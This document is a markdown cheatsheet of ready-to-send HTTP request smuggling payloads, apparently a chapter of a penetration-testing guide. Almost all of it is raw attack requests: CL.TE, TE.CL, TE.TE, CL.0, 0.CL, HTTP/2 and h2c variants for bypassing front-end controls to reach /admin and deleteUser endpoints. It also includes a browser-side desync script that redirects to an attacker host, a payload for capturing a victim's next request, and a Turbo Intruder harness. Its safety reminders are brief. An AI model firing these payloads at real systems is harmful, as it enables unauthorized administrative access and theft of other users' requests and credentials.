# Payloads & Cheatsheet

Copy-paste raw requests per class. **Replace `‹…›`**, **recount every `Content-Length` and
chunk size after any edit**, and send with byte-exact `\r\n` on a **single connection you
control** (Burp: "Send group in sequence — single connection", with "Update Content-Length"
**off**; or Turbo Intruder). Keep PoCs scoped and safe — see `06` for the live-target rules.

> ⚑ Blank line = `CRLF CRLF`. `[LF]`/`[SP]`/`[TAB]`/`[VT]`/`[FF]` = exact bytes. Chunk
> sizes are **hex**. Burp may silently CRLF-ify bare LF — use HTTP Request Smuggler /
> patched Turbo Intruder for bare-LF payloads.

---

## Timing probes (SAFE — do these first)

**CL.TE timing** (BE honors TE, left waiting for next chunk):
```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: 4
Transfer-Encoding: chunked

1
A
X
```

**TE.CL timing** (BE honors CL=6, only gets 1 body byte → hangs):
```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: 6
Transfer-Encoding: chunked

0

X
```

**Control** (must NOT hang): a plain `GET / HTTP/1.1` with correct framing. Compare.

---

## CL.TE

**Confirm (differential, you absorb it):** send this, then a normal `GET /` on the same
connection; your follow-up gets prefixed.
```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404zqxj HTTP/1.1
X-Foo: 
```

**Control-bypass (reach /admin):**
```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: 54
Transfer-Encoding: chunked

0

GET /admin/deleteUser?username=‹TEST-ACCT› HTTP/1.1
X-Ignore: 
```

---

## TE.CL

⚑ `Content-Length` must cover only up to the first CRLF after the chunk size; the chunk
size (`5c` below) must cover the whole smuggled request through `0\r\n\r\n`. Recount!
```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: 4
Transfer-Encoding: chunked

5c
GPOST /admin HTTP/1.1
Host: ‹TARGET›
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0

```

---

## TE.TE (obfuscated — try the matrix in `07`)

```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: 4
Transfer-Encoding: chunked
Transfer-Encoding: cow

5c
GPOST /admin HTTP/1.1
Host: ‹TARGET›
Content-Length: 15

x=1
0

```
Swap the obfuscation (`Transfer-Encoding : chunked`, `Transfer-Encoding:[VT]chunked`,
duplicate valid+bogus, bare-LF) until exactly one server flips.

---

## CL.0 (no Transfer-Encoding → WAF-friendly)

Target an endpoint whose BE ignores the body (static/redirect/OPTIONS):
```
POST /assets/logo.png HTTP/1.1
Host: ‹TARGET›
Content-Length: 34

GET /admin HTTP/1.1
X-Ignore: x
```
⚑ If the FE rejects a body on `GET`, keep the outer method `POST`/`OPTIONS`.

---

## 0.CL + early-response gadget

```
POST /con HTTP/1.1
Host: ‹IIS-TARGET›
Content-Length: 23

GET /smuggled HTTP/1.1
X: X
```
Gadgets to try for the early response: `/con`, `/nul`, `/aux` (IIS), trailing-slash/canonical
redirects, oversized-URL error. Then convert to CL.0 via **double-desync** (`05` §5).

---

## TE.0 (chunked-driven zero-length BE; e.g. GCP LB over HTTP/1.1)

```
OPTIONS / HTTP/1.1
Host: ‹TARGET›
Transfer-Encoding: chunked

50
GET /admin/ HTTP/1.1
Host: ‹TARGET›
Foo: bar
0

```

---

## Duplicate Content-Length (CL.CL)

```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: 0
Content-Length: 44

GET /admin HTTP/1.1
Host: ‹TARGET›
X-Ignore: 
```

---

## HTTP/2 (set these as h2 headers in Burp's HTTP/2 tab; disable auto-length)

**H2.CL:**
```
:method=POST  :path=/  :authority=‹TARGET›  :scheme=https
content-length: 0

GET /admin HTTP/1.1
Host: ‹TARGET›
Foo: x
```

**H2.TE:**
```
:method=POST  :path=/  :authority=‹TARGET›  :scheme=https
transfer-encoding: chunked

0

GET /admin HTTP/1.1
Host: ‹TARGET›
```

**H2 CRLF header injection** (header value contains literal `\r\n`):
```
foo:  bar\r\ntransfer-encoding: chunked
```

**H2 request splitting** (full second request in a value):
```
foo:  bar\r\n\r\nGET /admin HTTP/1.1\r\nHost: ‹TARGET›\r\nX-Ignore: x
```

---

## h2c upgrade smuggling (tunnelling)

```
GET / HTTP/1.1
Host: ‹TARGET›
Upgrade: h2c
HTTP2-Settings: AAMAAABkAAQAAP__
Connection: Upgrade, HTTP2-Settings
```
Then drive with `h2csmuggler.py -x https://‹TARGET›/ ‹smuggled-path›`.

---

## Expect-based desync

**Vanilla → 0.CL:**
```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: ‹n›
Expect: 100-continue

GET /admin HTTP/1.1
Host: ‹TARGET›
```

**Obfuscated (CVE-2025-32094 style, Akamai):**
```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: ‹n›
Expect:[TAB]100-continue

GET /admin HTTP/1.1
Host: ‹TARGET›
```
Also try `Expect: y 100-continue` (GitLab) and bare-LF variants.

---

## Connection-state / first-request routing (pipelined, no CL/TE trick)

```
GET / HTTP/1.1
Host: ‹ALLOWED-PUBLIC-VHOST›

GET /admin HTTP/1.1
Host: ‹INTERNAL-ADMIN-VHOST›
```

---

## Client-side desync (browser-only, from an attacker page)

```html
<script>
fetch('https://‹TARGET›/', {
  method:'POST',
  body:'GET /redirect?url=https://‹YOUR-HOST›/ HTTP/1.1\r\nHost: ‹TARGET›\r\nFoo: ',
  mode:'no-cors', credentials:'include'
}).then(()=> location='https://‹TARGET›/');
</script>
```

---

## Request-capture (steal victim's next request) — PoC accounts only

```
POST /comment HTTP/1.1
Host: ‹TARGET›
Content-Length: ‹oversized›
Transfer-Encoding: chunked

0

POST /comment HTTP/1.1
Host: ‹TARGET›
Content-Type: application/x-www-form-urlencoded
Content-Length: 400

comment=
```

---

## Turbo Intruder single-connection harness (skeleton)

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           requestsPerConnection=100,
                           pipeline=False)
    # attack request (smuggles the prefix)
    engine.queue(target.req)
    # follow-up(s) YOU absorb — never leave the socket for a stranger
    for i in range(5):
        engine.queue('GET / HTTP/1.1\r\nHost: %s\r\n\r\n' % target.host)

def handleResponse(req, interesting):
    table.add(req)
```
⚑ `concurrentConnections=1` keeps the smuggle on one socket you own. For 0.CL offset
finding, use the shipped `0cl-find-offset.py`. For bare-LF/Expect, use the patched HTTP
client from HTTP Request Smuggler v3.0.

---

## Quick class picker

| Signal | Class | Section |
|--------|-------|---------|
| CL.TE timing hangs | CL.TE | above / `03` A1 |
| TE.CL timing hangs | TE.CL | above / `03` A2 |
| Both TE-aware | TE.TE (obfuscate) | `07` matrix |
| WAF blocks TE | CL.0 / 0.CL / Expect | above / `05` |
| Edge speaks h2 | H2.CL/TE/0, downgrade | `04` |
| No upstream reuse | client-side / tunnelling / h2c | `05`, `04` |
| FE trusts first req only | connection-state | above / `05` §8 |
| Proxy mishandles Expect | Expect-based | above / `05` §9 |

> Next: `09-methodology-and-tools.md` for the end-to-end workflow and tooling.
